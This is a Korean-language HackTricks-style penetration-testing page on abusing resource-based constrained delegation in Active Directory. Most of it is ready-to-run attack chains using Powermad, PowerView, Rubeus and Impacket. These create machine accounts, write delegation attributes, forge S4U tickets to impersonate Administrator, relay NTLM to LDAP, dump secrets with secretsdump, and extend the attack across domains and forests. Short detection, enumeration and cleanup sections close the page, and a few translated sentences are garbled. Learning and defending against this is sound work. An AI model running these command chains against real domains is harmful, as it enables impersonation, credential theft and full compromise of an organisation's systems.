# <span class="translation-source-anchor" id="resource-based-constrained-delegation"></span>리소스 기반 제한 위임

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basics-of-resource-based-constrained-delegation"></span>리소스 기반 제한 위임 기초

리소스 기반 제한 위임(RBCD)은 [제한 위임](constrained-delegation.md)과 비슷하지만 신뢰 방향이 반대입니다. 기존 제한 위임은 보안 주체가 위임할 수 있는 서비스를 기록하는 반면, RBCD는 **대상 리소스**에 어떤 보안 주체가 해당 리소스에 사용자를 가장할 수 있는지 기록합니다.<sup>[[12]](#references)</sup>

대상 개체의 _**msDS-AllowedToActOnBehalfOfOtherIdentity**_ 특성에는 해당 리소스에서 다른 ID를 대신해 동작할 수 있는 보안 주체를 식별하는 보안 설명자가 포함됩니다.

또 다른 중요한 차이점은 **컴퓨터 계정에 대한 쓰기 권한** (`GenericAll`, `GenericWrite`, `WriteDacl`, `WriteProperty` 및 이와 유사한 권한)이 충분한 보안 주체는 _**msDS-AllowedToActOnBehalfOfOtherIdentity**_ 를 설정할 수 있다는 점입니다. 기존 제한 위임을 구성하려면 일반적으로 더 높은 권한의 관리자 액세스가 필요합니다.<sup>[[1]](#references)</sup>

더 정확히 말하면, 클래식 제한 위임 설정을 변경하려면 일반적으로 도메인 컨트롤러의 `SeEnableDelegationPrivilege` 권한이 필요하며, 이 권한은 보통 매우 높은 권한을 가진 관리자만 보유합니다. RBCD에서는 대상 개체의 보안 설명자가 결정 기준이 되므로, 해당 사용자 권한이 없어도 관련 컴퓨터 개체 속성에 대한 쓰기 권한만으로 충분할 수 있습니다.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="new-concepts"></span>새로운 개념

`userAccountControl`의 **`TrustedToAuthForDelegation`** 플래그는 흔히 **S4U2Self**의 필수 조건으로 설명되지만, 이는 완전한 설명이 아닙니다.\
SPN이 있는 서비스 보안 주체는 이 플래그 없이도 S4U2Self를 요청할 수 있습니다. `TrustedToAuthForDelegation`이 설정되어 있으면 반환된 서비스 티켓은 **전달 가능**합니다. 설정되어 있지 않으면 티켓은 일반적으로 **전달 불가**합니다.<sup>[[5]](#references)</sup>

기존 제한 위임은 S4U2Proxy 단계에서 **전달 불가 TGS**를 거부합니다. RBCD는 대상의 보안 설명자가 요청 서비스를 허용하는 경우 해당 S4U2Self 티켓을 받아들일 수 있습니다.<sup>[[1]](#references)[[2]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="attack-structure"></span>공격 구조

> **쓰기 권한에 준하는 권한**으로 **컴퓨터 계정**을 제어할 수 있다면 해당 컴퓨터에 대한 권한 있는 액세스 권한을 얻을 수 있습니다.

공격자가 이미 피해자 컴퓨터 개체에 대한 **쓰기 권한에 준하는 권한**을 보유하고 있다고 가정합니다.

1. 공격자는 **SPN**이 있는 계정을 **침해**하거나 **새로 만듭니다** ("Service A"). 기본적으로 인증된 도메인 사용자는 **_MachineAccountQuota_** 로 제어되는 최대 10개의 컴퓨터 개체를 만들 수 있습니다. 컴퓨터 개체에는 사용할 수 있는 SPN이 자동으로 지정됩니다.
2. 공격자는 피해자 컴퓨터(ServiceB)에 대한 **WRITE 권한을 악용**해, 해당 피해자 컴퓨터(ServiceB)에서 ServiceA가 **모든 사용자를 가장할 수 있도록 리소스 기반 제한 위임을 구성**합니다.
3. 공격자는 Rubeus를 사용하여 Service A에서 Service B로, **Service B에 대한 권한 있는 액세스 권한이 있는** 사용자를 대상으로 **전체 S4U 공격** (S4U2Self 및 S4U2Proxy)을 수행합니다.
   1. S4U2Self(침해되었거나 생성된 SPN 계정에서): **Service A에 대한 Administrator를 나타내는 TGS**를 요청합니다(전달 불가).
   2. S4U2Proxy: 해당 **전달 불가 TGS**를 사용해 **피해자 호스트**에 대한 **Administrator**를 나타내는 서비스 티켓을 요청합니다.
   3. 대상 리소스의 보안 설명자에서 Service A를 허용하므로, 이 RBCD 흐름에서는 전달 불가 티켓도 여전히 작동할 수 있습니다.
4. 공격자는 **티켓 전달(pass-the-ticket)** 을 통해 **사용자를 가장**하여 **피해자의 ServiceB에 액세스**할 수 있습니다.<sup>[[1]](#references)</sup>

`MachineAccountQuota=0`이면 기본 컴퓨터 생성 경로는 차단되지만, 대상 컴퓨터 개체에 대한 쓰기 권한이나 기존 계정에 대한 제어 권한까지 제거되지는 않습니다. SPN이 없는 제어 가능한 일반 사용자를 [SPN 없는 U2U 방식](#spn-less-cross-domain--cross-forest-rbcd)을 통해 위임 주체로 사용할 수 있는 경우도 있으며, 같은 도메인 내에서도 가능합니다. 이 경로를 이용하려면 여전히 유효한 RBCD 쓰기 권한, 위임 사용자의 자격 증명에 대한 제어, 위임 가능한 가장 대상 ID, 호환되는 Kerberos 암호화 동작, 그리고 계정을 중단시키는 NT 해시 변경이 필요합니다. 이 항목들은 별도의 전제 조건으로 취급해야 합니다. RBCD 특성이 비어 있거나 할당량이 0이라는 사실만으로 성공 여부나 안전성이 입증되는 것은 아닙니다.

기존 RBCD 설명자는 위임 컴퓨터를 직접 지정하는 대신 **그룹**을 지정할 수도 있습니다. SPN이 설정된 컴퓨터 계정을 제어할 수 있고 해당 계정을 그룹에 추가할 수 있다면, 새 그룹 구성원 자격을 통해 대상 컴퓨터의 RBCD 특성을 변경하지 않고도 위임 경로를 확보할 수 있습니다. 이 경로가 작동한다고 결론 내리기 전에 그룹의 유효한 구성원 쓰기 ACL(거부 ACE 포함), 중첩된 구성원 관계와 토큰 갱신, 설명자의 트러스티 SID, 가장 대상 계정의 위임 제한, 대상 서비스 SPN을 확인하세요.

도메인의 _**MachineAccountQuota**_ 를 확인하려면 다음을 사용할 수 있습니다:

```bash
Get-DomainObject -Identity "dc=domain,dc=local" -Domain domain.local | select MachineAccountQuota
```

## <span class="translation-source-anchor" id="attack"></span>공격

### <span class="translation-source-anchor" id="creating-a-computer-object"></span>컴퓨터 개체 만들기

**[powermad](https://github.com/Kevin-Robertson/Powermad)를 사용하면** 도메인 내에 컴퓨터 개체를 만들 수 있습니다:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
import-module powermad
New-MachineAccount -MachineAccount SERVICEA -Password $(ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose

# Check if created
Get-DomainComputer SERVICEA
```

### <span class="translation-source-anchor" id="configuring-resource-based-constrained-delegation"></span>리소스 기반 제한 위임 구성

**Active Directory PowerShell 모듈 사용**<sup>[[4]](#references)</sup>

```bash
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount SERVICEA$ #Assign delegation privileges
Get-ADComputer $targetComputer -Properties PrincipalsAllowedToDelegateToAccount #Check that it worked
```

**powerview 사용**<sup>[[3]](#references)</sup>

```bash
$ComputerSid = Get-DomainComputer FAKECOMPUTER -Properties objectsid | Select -Expand objectsid
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$ComputerSid)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer $targetComputer | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}

#Check that it worked
Get-DomainComputer $targetComputer -Properties 'msds-allowedtoactonbehalfofotheridentity'

msds-allowedtoactonbehalfofotheridentity
----------------------------------------
{1, 0, 4, 128...}
```

### <span class="translation-source-anchor" id="performing-a-complete-s4u-attack-windowsrubeus"></span>전체 S4U 공격 수행(Windows/Rubeus)

먼저 암호 `123456`으로 새 컴퓨터 개체를 만들었으므로 해당 암호의 해시가 필요합니다:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local
```

그러면 해당 계정의 RC4 및 AES 해시가 출력됩니다.\
이제 공격을 수행할 수 있습니다:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<aes256 hash> /aes128:<aes128 hash> /rc4:<rc4 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /domain:domain.local /ptt
```

Rubeus의 `/altservice` 매개변수를 사용하면 한 번만 요청해도 여러 서비스용 티켓을 생성할 수 있습니다:

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<AES 256 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /altservice:krbtgt,cifs,host,http,winrm,RPCSS,wsman,ldap /domain:domain.local /ptt
```

> [!CAUTION]
> 사용자는 **"계정은 민감하며 위임할 수 없습니다."** 로 표시할 수 있습니다. 이 플래그가 활성화되면 이 위임 흐름을 통해 해당 계정을 가장할 수 없습니다. BloodHound는 분석 중에 이 속성을 표시합니다.

### <span class="translation-source-anchor" id="linux-tooling-end-to-end-rbcd-with-impacket-2024"></span>Linux 도구: Impacket을 이용한 엔드투엔드 RBCD(2024년 이후)

Linux에서 작업하는 경우 공식 Impacket 도구를 사용해 전체 RBCD 체인을 수행할 수 있습니다:<sup>[[6]](#references)[[7]](#references)</sup>

```bash
# 1) Create attacker-controlled machine account (respects MachineAccountQuota)
impacket-addcomputer -computer-name 'FAKE01$' -computer-pass 'P@ss123' -dc-ip 192.168.56.10 'domain.local/jdoe:Summer2025!'

# 2) Grant RBCD on the target computer to FAKE01$
#    -action write appends/sets the security descriptor for msDS-AllowedToActOnBehalfOfOtherIdentity
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -dc-ip 192.168.56.10 -action write 'domain.local/jdoe:Summer2025!'

# 3) Request an impersonation ticket (S4U2Self+S4U2Proxy) for a privileged user against the victim service
impacket-getST -spn cifs/victim.domain.local -impersonate Administrator -dc-ip 192.168.56.10 'domain.local/FAKE01$:P@ss123'

# 4) Use the ticket (ccache) against the target service
export KRB5CCNAME=$(pwd)/Administrator.ccache
# Example: dump local secrets via Kerberos (no NTLM)
impacket-secretsdump -k -no-pass Administrator@victim.domain.local
```

참고
- LDAP 서명/LDAPS가 강제되는 경우 `impacket-rbcd -use-ldaps ...`를 사용하세요.
- AES 키를 우선 사용하세요. 최신 도메인 중 상당수는 RC4를 제한합니다. Impacket과 Rubeus는 모두 AES 전용 흐름을 지원합니다.
- Impacket은 일부 도구에서 `sname`(“AnySPN”)을 바꿀 수 있지만, 가능하면 올바른 SPN(예: CIFS/LDAP/HTTP/HOST/MSSQLSvc)을 사용하세요.

### <span class="translation-source-anchor" id="reflective-rbcd-for-an-spn-less-kerberos-only-delegator"></span>SPN이 없는 Kerberos 전용 위임자를 위한 리플렉티브 RBCD

**`msDS-AllowedToDelegateTo`는 있지만 SPN이나 `TrustedToAuthForDelegation`은 없는** 침해된 사용자는 일반적인 S4U2Self로 일반적인 S4U2Self를 사용하는 [Kerberos 전용 제한 위임](constrained-delegation.md#protocol-transition-vs-kerberos-only-constrained-delegation)<sup>[[1]](#references)[[18]](#references)</sup> 해당 사용자가 **자신의** AD 개체에 RBCD를 쓸 수 있다면, 공격자가 제어하는 SPN 보유 계정이 먼저 사용자에게*위임*할 수 있습니다.<sup>[[1]](#references)[[18]](#references)</sup> 이 RBCD 홉은 가장된 사용자가 SPN 없는 계정에 사용할 전달 가능한 티켓을 생성하며, 이 티켓은 침해된 계정의 기존 위임 허용 목록에 있는 SPN을 대상으로 하는 두 번째 S4U2Proxy 요청의 증거가 됩니다.<sup>[[18]](#references)[[19]](#references)</sup>

SPN 없는 첫 번째 홉에서는 헬퍼 계정의 S4U2Proxy 요청에 **U2U**를 사용해야 합니다. `enc-tkt-in-skey`는 SPN 키를 조회하는 대신 KDC가 위임자의 TGT 세션 키로 티켓을 암호화하도록 합니다.<sup>[[18]](#references)[[19]](#references)</sup> KDC에는 `PA-PAC-OPTIONS`의 RBCD 비트와 위임자의 TGT, S4U2Self 증거 티켓도 필요합니다.<sup>[[18]](#references)[[20]](#references)</sup> 작성자의 Impacket `getST.py` 포크는 이 요청에 `-nospn`과 `-tgt`를 추가합니다. `-nospn`/`-tgt` 지원은 상위 저장소의 Impacket PR #2324에 포함되어 있으므로, 기본 `getST.py`에서도 해당 단계를 지원한다고 가정하지 말고 링크된 포크를 사용하세요.<sup>[[18]](#references)[[20]](#references)</sup>

이 예에서는 `svc_web`이 침해되었고, 자체 RBCD 특성을 수정할 수 있으며, `host/dc01.corp.local`로 위임할 수 있다고 가정합니다. 또한 SPN을 보유한 헬퍼 계정을 만들 수 있고, RC4가 허용되며, 선택한 `Administrator` 계정이 위임 가능한 상태라고 가정합니다. 침해된 계정의 NT 해시로 **RC4 TGT**를 요청합니다. 작성자의 포크에서 **첫 번째** `getST.py`를 실행합니다. `describeTicket.py`의 출력을 확인하고, 아래에 해당 출력의 **RC4 TGT 세션 키**를 입력합니다. 마지막 `getST.py`는 기본 Impacket 버전을 사용해도 됩니다. NT 해시를 변경하기 **전에** TGT를 요청하세요. 이 변경으로 서비스 계정은 비밀번호를 재설정할 때까지 작동하지 않습니다.<sup>[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

```bash
pypykatz crypto nt 'OldPass!'
getTGT.py -hashes ':<CURRENT_NT_HASH>' 'corp.local/svc_web' -dc-ip 10.0.0.10
describeTicket.py svc_web.ccache
addcomputer.py -computer-name 'HELPER$' -computer-pass 'HelperPass!' -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
rbcd.py -delegate-from 'HELPER$' -delegate-to svc_web -action write -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
changepasswd.py 'corp.local/svc_web:OldPass!@10.0.0.10' -newhashes ':<RC4_TGT_SESSION_KEY>'
python3 ./getST.py -u2u -impersonate Administrator -nospn svc_web -tgt svc_web.ccache -dc-ip 10.0.0.10 'corp.local/HELPER$:HelperPass!'
KRB5CCNAME=svc_web.ccache impacket-getST -impersonate Administrator -spn host/dc01.corp.local -additional-ticket 'Administrator@svc_web@CORP.LOCAL.ccache' -k -no-pass -dc-ip 10.0.0.10 'corp.local/svc_web'
```

아래의 [SPN 없는 RBCD 경로](#spn-less-cross-domain--cross-forest-rbcd)와 달리, 이 체인에서는 SPN 없는 계정이 **RBCD 대상이 된 다음 기존 KCD 위임자 역할**을 합니다. 그래도 SPN을 가진 다른 제어 계정이 필요합니다. `MachineAccountQuota=0`인 경우 이미 제어 중인 SPN 계정을 새 컴퓨터 대신 사용할 수 있습니다. 할당량이 0인 것만으로는 이 경로를 차단할 수 없습니다.<sup>[[18]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="cross-domain--cross-forest-rbcd"></span>도메인 간 및 포리스트 간 RBCD

제어 중인 **위임 주체**가 **리소스 컴퓨터**와 **다른 도메인** (또는 **다른 포리스트**)에 있어도 악용 방식은 여전히 **RBCD**이지만, 티켓 흐름은 일반적인 단일 도메인 방식인 `S4U2Self -> S4U2Proxy`와는 달라집니다.

### <span class="translation-source-anchor" id="cross-domain-rbcd-configure-the-foreign-principal-by-sid"></span>도메인 간 RBCD: SID로 외부 주체 구성

`msDS-AllowedToActOnBehalfOfOtherIdentity`를 **다른 도메인**에서 설정할 때, 외부 컴퓨터/사용자를 대상 도메인의 LDAP에서 **이름으로 확인하지 못할** 수 있습니다. 이 경우 sAMAccountName/UPN 대신 외부 주체의 **SID**를 사용해 위임 항목을 구성하세요.

이는 `ntlmrelayx.py`로 NTLM을 LDAP에 릴레이할 때 특히 중요합니다.<sup>[[9]](#references)</sup>

```bash
sudo ntlmrelayx.py -smb2support -t ldap://192.168.90.217 \
  --no-dump --no-da --no-validate-privs \
  --delegate-access \
  --escalate-user S-1-5-21-3104832133-133926542-3798009529-1106 \
  --sid
```

Notes:
- `--sid`는 위임 계정이 대상 도메인에 속하지 않을 때 필요한 옵션으로, `ntlmrelayx.py`가 `--escalate-user`를 SID로 처리하도록 합니다.
- 도구에 `User not found in LDAP`가 표시되더라도, 보안 설명자가 외부 SID를 직접 저장하므로 위임 설정은 성공할 수 있습니다.

### <span class="translation-source-anchor" id="cross-domain-rbcd-cross-realm-s4u-sequence"></span>도메인 간 RBCD: 영역 간 S4U 순서

외부 주체가 `msDS-AllowedToActOnBehalfOfOtherIdentity`에 추가되면, 작동하는 도메인 간 흐름은 다음과 같습니다.<sup>[[9]](#references)[[13]](#references)</sup>

1. 위임 주체의 자체 도메인에서 해당 주체의 **TGT**를 가져옵니다.
2. `krbtgt/<target-domain>`에 대한 **참조 TGT**를 요청합니다.
3. 대상 도메인의 DC에서 가장할 사용자를 위한 **영역 간 S4U2Self 참조 티켓**을 요청합니다.
4. 위임자 도메인에서 해당 사용자의 실제 **S4U2Self** 티켓을 요청합니다.
5. 위임자 도메인에서 **S4U2Proxy**를 수행해 대상 도메인에 대한 참조 티켓을 가져옵니다.
6. 대상 도메인의 DC에서 최종 **S4U2Proxy**를 수행해 `cifs/host.target`, `host/host.target` 등의 서비스 티켓을 가져옵니다.

이러한 이유로 기본 Linux 도구는 도메인 간 RBCD에서 실패하는 경우가 많습니다.<sup>[[9]](#references)</sup>
- `TGS-REQ`에서 요청의 **영역**이 사용된 TGT의 영역과 달라야 할 수 있습니다.
- 체인에는 `S4U2Self` 또는 `S4U2Self` 직후 단일 `S4U2Proxy`를 수행하는 것만이 아니라 **독립적인 S4U2Proxy 단계**가 필요합니다.

### <span class="translation-source-anchor" id="cross-domain-rbcd-from-linux"></span>Linux에서 도메인 간 RBCD 수행

Synacktiv는 두 KDC를 명시적으로 처리해 Linux에서 영역 간 순서를 재현하는 Impacket `getST.py` 구현을 공개했습니다.<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py dev.asgard.local/rbcd_test\$:R[...]5 -k \
  -dc-ip 192.168.90.131 \
  -targetdc 192.168.90.217 \
  -targetdomain asgard.local \
  -impersonate thor_adm \
  -spn cifs/workstation.asgard.local

KRB5CCNAME=thor_adm@cifs_workstation.asgard.local@ASGARD.LOCAL.ccache \
  ./smbclient.py "asgard.local/thor_adm@workstation.asgard.local" \
  -k -no-pass -dc-ip 192.168.90.217
```

실제로 새 인수는 다음과 같습니다.
- `-dc-ip`: **위임** 도메인의 DC
- `-targetdomain`: **리소스 컴퓨터**의 도메인
- `-targetdc`: **리소스** 도메인의 DC

### <span class="translation-source-anchor" id="cross-forest-rbcd-limitations"></span>포리스트 간 RBCD의 제한 사항

포리스트 간 RBCD에는 중요한 제한이 있습니다. **가장할 사용자는 위임 주체와 동일한 포리스트에 속해야 합니다**. 즉, 제어 중인 머신 계정이 `valhalla.local`에 있고 대상 리소스가 `asgard.local`에 있다면, 일반적으로 RBCD를 통해 해당 리소스에서 임의의 `asgard.local` 사용자를 가장할 수 **없습니다** .<sup>[[9]](#references)</sup>

다음과 같은 경우에는 여전히 악용할 수 있습니다.
- **위임 포리스트**의 사용자가 다른 포리스트의 리소스 호스트에서 **로컬 관리자** (또는 그에 준하는 권한 보유자)인 경우
- 트러스트를 통해 필요한 인증 경로가 허용되고, 대상 컴퓨터의 보안 설명자에서 외부 SID가 허용됩니다.

### <span class="translation-source-anchor" id="cross-forest-rbcd-protocol-quirks"></span>포리스트 간 RBCD 프로토콜의 특이점

포리스트 간 RBCD는 단순히 “도메인 간 연결에 트러스트를 더한 것”이 아닙니다. 관찰된 흐름에는 일반적인 도구가 과거에 놓치곤 했던 두 가지 특이점이 포함됩니다.<sup>[[9]](#references)</sup>

1. **PA-PAC-OPTIONS=branch-aware**를 설정하는 추가 **`PA-PAC-OPTIONS=branch-aware`** 요청
2. 다른 암호화 유형을 요청했더라도 최종 서비스 티켓이 **RC4**를 사용해 반환될 수 있음

실제 흐름은 다음과 같습니다.

1. 포리스트 A에서 위임 주체의 TGT를 가져옵니다.
2. 포리스트 A에서 가장할 사용자에 대해 **S4U2Self**를 요청합니다.
3. 포리스트 A에서 **S4U2Proxy**를 요청하여 포리스트 B에 대한 참조 TGT를 가져옵니다.
4. 포리스트 A에서 두 번째 **S4U2Proxy**를 **추가 티켓으로 S4U2Self 티켓을 포함하지 않고** 요청하되 `branch-aware`를 활성화하여 포리스트 B에 대한 또 다른 참조 TGT를 가져옵니다.
5. 선택적으로 포리스트 B에서 위임 주체에 대한 일반 서비스 티켓을 요청합니다(최종 악용에는 이 티켓이 필요하지 않습니다).
6. 3단계와 4단계에서 가져온 참조 티켓을 사용해 포리스트 B에서 가장할 포리스트 A 사용자가 대상 SPN에 액세스하도록 최종 **S4U2Proxy** 티켓을 요청합니다.

### <span class="translation-source-anchor" id="cross-forest-rbcd-from-linux"></span>Linux에서의 포리스트 간 RBCD

동일한 Synacktiv Impacket 브랜치에는 이 로직을 위한 `-forest` 스위치가 추가되어 있습니다.<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py -spn 'cifs/workstation.asgard.local' \
  -impersonate 'v_thor' \
  -dc-ip VALHALLA.local \
  valhalla.local/'desktop$' \
  -targetdc ASGARD.local \
  -targetdomain asgard.local \
  -aesKey 4[...]f \
  -forest
```

### <span class="translation-source-anchor" id="recursive-multi-domain-rbcd-3-domains"></span>재귀적 다중 도메인 RBCD(3개 이상 도메인)

**다중 도메인 포리스트**에서는 **S4U2Self**와 **S4U2Proxy**가 모두 한 번의 참조에서 멈추지 않고 **재귀적으로** 수행될 수 있습니다.

- **재귀적 S4U2Self**: 첫 번째 `S4U2Self`는 **가장할 사용자의 도메인**으로 전송되고, 중간 부모/자식 도메인 간 홉은 `TGS-REQ`를 통한 일반 참조를 사용해 `krbtgt/<REALM>` 마지막 **`S4U2Self`** 는 **위임 주체 자체의 도메인**에서 전송됩니다.
- 따라서 컴퓨터 계정의 **TGT만 보유해도** 같은 포리스트의 다른 도메인에 있는 **관리자**를 가장하고 `cifs/host`, `host/host`, `wsman/host` 등을 요청할 수 있습니다.
- **재귀적 S4U2Proxy**도 같은 방식으로 트러스트 체인을 따릅니다. 중간 홉에서는 이전 티켓을 TGT로 재사용해 다음 `krbtgt/<REALM>` 참조를 요청하고, 마지막 홉에서만 최종 서비스 티켓을 반환합니다.<sup>[[10]](#references)</sup>

실제 동일 포리스트 예시는 다음과 같습니다.

```bash
KRB5CCNAME=MIN-FRPERSO-01\$.ccache getST.py 'minus.sub.frperso.local/MIN-FRPERSO-01$' -k -no-pass \
  -impersonate Administrator@frperso.local -self \
  -altservice cifs/min-frperso-01.minus.sub.frperso.local

KRB5CCNAME=Administrator@frperso.local@cifs_min-frperso-01.minus.sub.frperso.local@MINUS.SUB.FRPERSO.LOCAL.ccache \
  smbclient.py frperso.local/Administrator@min-frperso-01.minus.sub.frperso.local -k -no-pass
```

### <span class="translation-source-anchor" id="spn-less-cross-domain--cross-forest-rbcd"></span>SPN이 없는 포리스트 간/도메인 간 RBCD

**위임 주체가 SPN이 없는 사용자라면** 마지막 재귀 `S4U2Self`는 **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** 오류와 함께 실패합니다. 해결 방법은 **마지막 홉에서만 `S4U2Self+U2U`로 재시도하는 것**입니다.<sup>[[10]](#references)</sup>

악용 체인 요약:

1. **NT 해시**로 인증하여 KDC가 **RC4-HMAC(etype 23)** 을 사용하도록 유도합니다.
2. 먼저 **`-self -u2u`** 를 요청하고, 해당 티켓은 이후 프록시 단계에 사용할 티켓과 분리해 둡니다.
3. `describeTicket.py`로 **TGT 세션 키**를 추출합니다.
4. `changepasswd.py -newhashes <session_key>`를 사용해 사용자의 **NT 해시**를 해당 **세션 키**로 바꿉니다.
5. 별도의 **`-proxy`** 요청에서 `S4U2Self+U2U` 티켓을 **`-additional-ticket`** 으로 재사용합니다.

```bash
getST.py sub.frperso.local/Administrator -hashes ':<nthash>' \
  -impersonate Administrator@frperso.local -self -u2u
describeTicket.py Administrator.ccache
changepasswd.py sub.frperso.local/Administrator@sub-frperso-01.sub.frperso.local \
  -hashes ':<nthash>' -newhashes <tgt_session_key>
KRB5CCNAME=Administrator.ccache getST.py sub.frperso.local/Administrator -k -no-pass \
  -impersonate Administrator@frperso.local -proxy -proxydomain frpublic.local \
  -spn cifs/frpublic-01.frpublic.local -additional-ticket '<u2u_ticket.ccache>'
```

운영상 유의 사항:

- **첫 번째 신뢰 홉이 이미 다른 포리스트인 경우**, Windows 기본 동작과 일치시키려면 **브랜치 인식** 알고리즘(`getST.py ... -forest`)을 우선 사용합니다. 외부 포리스트가 체인의 **후반부**에 도달하는 경우에는 브랜치 비인식 재귀 흐름도 여전히 작동할 수 있습니다.<sup>[[9]](#references)</sup>
- 최신 **Windows Server 2022/2025** DC에서는 RC4 사용 중단으로 인해 강제로 RC4를 사용하면 **`KDC_ERR_ETYPE_NOSUPP`** 오류가 발생할 수 있습니다. 이 경우 기존 SPN 기반 RBCD는 AES로 여전히 작동하더라도 **SPN 없는 RBCD는 불가능**해질 수 있습니다.<sup>[[15]](#references)</sup>
- 사용자의 해시/암호를 변경하기 **전에 `S4U2Self+U2U`를 실행**하세요. `SamrChangePasswordUser`는 계정의 Kerberos AES 키를 **다시 계산하지** 않으므로, 먼저 암호를 변경하면 이후 티켓 요청이 실패할 수 있습니다.<sup>[[14]](#references)</sup>
- 가장된 계정은 여전히 **위임 가능**해야 합니다: **Protected Users** 및 **`NOT_DELEGATED`** 가 설정된 계정이나 **"계정이 중요하므로 위임할 수 없음"** 설정이 적용된 계정은 체인을 차단합니다.

## <span class="translation-source-anchor" id="detection--hardening-notes"></span>탐지 및 보안 강화 참고 사항

- 도메인/포리스트 간 RBCD 경로는 여전히 대개 **ACL 악용** 또는 **LDAP 릴레이**를 통해 만들어집니다. 일반적인 설정 경로를 차단하려면 DC에서 **LDAP 서명**과 **LDAP 채널 바인딩**을 적용하세요.
- 컴퓨터 개체에서 `msDS-AllowedToActOnBehalfOfOtherIdentity`에 쓸 수 있는 사용자를 감사하고, **외부 보안 주체**를 포함해 저장된 SID를 확인하세요.
- 신뢰 관계가 많은 환경에서는 **선택적 인증**, **SID 필터링**, 그리고 외부 포리스트 사용자가 리소스 호스트에서 **로컬 관리자** 권한을 갖고 있는지 검토하세요.

### <span class="translation-source-anchor" id="accessing"></span>액세스

마지막 명령줄은 **전체 S4U 공격을 수행하고 TGS를 주입**하여 메모리의 **메모리**에서 Administrator 계정의 TGS를 피해자 호스트에 주입합니다.\
이 예에서는 Administrator 계정으로 **CIFS** 서비스의 TGS를 요청했으므로 **C$** 에 액세스할 수 있습니다:

```bash
ls \\victim.domain.local\C$
```

### <span class="translation-source-anchor" id="abuse-different-service-tickets"></span>다양한 서비스 티켓 악용하기

[**사용 가능한 서비스 티켓은 여기에서**](silver-ticket.md#available-services) 알아보세요.

## <span class="translation-source-anchor" id="enumerating-auditing-and-cleanup"></span>열거, 감사 및 정리

### <span class="translation-source-anchor" id="enumerate-computers-with-rbcd-configured"></span>RBCD가 구성된 컴퓨터 열거

PowerShell(SD를 디코딩해 SID 확인):

```powershell
# List all computers with msDS-AllowedToActOnBehalfOfOtherIdentity set and resolve principals
Import-Module ActiveDirectory
Get-ADComputer -Filter * -Properties msDS-AllowedToActOnBehalfOfOtherIdentity |
  Where-Object { $_."msDS-AllowedToActOnBehalfOfOtherIdentity" } |
  ForEach-Object {
    $raw = $_."msDS-AllowedToActOnBehalfOfOtherIdentity"
    $sd  = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList $raw, 0
    $sd.DiscretionaryAcl | ForEach-Object {
      $sid  = $_.SecurityIdentifier
      try { $name = $sid.Translate([System.Security.Principal.NTAccount]) } catch { $name = $sid.Value }
      [PSCustomObject]@{ Computer=$_.ObjectDN; Principal=$name; SID=$sid.Value; Rights=$_.AccessMask }
    }
  }
```

Impacket(한 명령으로 읽거나 비우기):

```bash
# Read who can delegate to VICTIM
impacket-rbcd -delegate-to 'VICTIM$' -action read 'domain.local/jdoe:Summer2025!'
```

### <span class="translation-source-anchor" id="cleanup--reset-rbcd"></span>RBCD 정리 / 재설정

- PowerShell(특성 지우기):

```powershell
Set-ADComputer $targetComputer -Clear 'msDS-AllowedToActOnBehalfOfOtherIdentity'
# Or using the friendly property
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount $null
```

- Impacket:

```bash
# Remove a specific principal from the SD
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -action remove 'domain.local/jdoe:Summer2025!'
# Or flush the whole list
impacket-rbcd -delegate-to 'VICTIM$' -action flush 'domain.local/jdoe:Summer2025!'
```

## <span class="translation-source-anchor" id="kerberos-errors"></span>Kerberos 오류

- **`KDC_ERR_ETYPE_NOTSUPP`**: Kerberos가 DES 또는 RC4를 사용하지 않도록 구성되어 있는데 RC4 해시만 제공했다는 뜻입니다. Rubeus에 최소한 AES256 해시를 제공하세요(또는 RC4, AES128, AES256 해시를 모두 제공하세요). 예: `[Rubeus.Program]::MainString("s4u /user:FAKECOMPUTER /aes256:CC648CF0F809EE1AA25C52E963AC0487E87AC32B1F71ACC5304C73BF566268DA /aes128:5FC3D06ED6E8EA2C9BB9CC301EA37AD4 /rc4:EF266C6B963C0BB683941032008AD47F /impersonateuser:Administrator /msdsspn:CIFS/M3DC.M3C.LOCAL /ptt".split())`
- 일반 사용자에 대해 `-self`를 수행할 때 발생하는 **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** : 위임 주체에 **SPN이 없을** 가능성이 큽니다. 일반적인 `S4U2Self` 대신 **마지막 홉**을 **`S4U2Self+U2U`** 로 다시 시도하세요.<sup>[[10]](#references)</sup>
- **SPN 없는 RBCD**에서 발생하는 **`KDC_ERR_ETYPE_NOSUPP`** : 최신 DC는 `S4U2Self+U2U`와 세션 키 대체 기법에 필요한 강제 **RC4-HMAC** 경로를 거부할 수 있습니다. 대신 AES를 사용하는 기존의 **SPN 기반** RBCD 경로를 시도하세요.<sup>[[10]](#references)[[15]](#references)</sup>
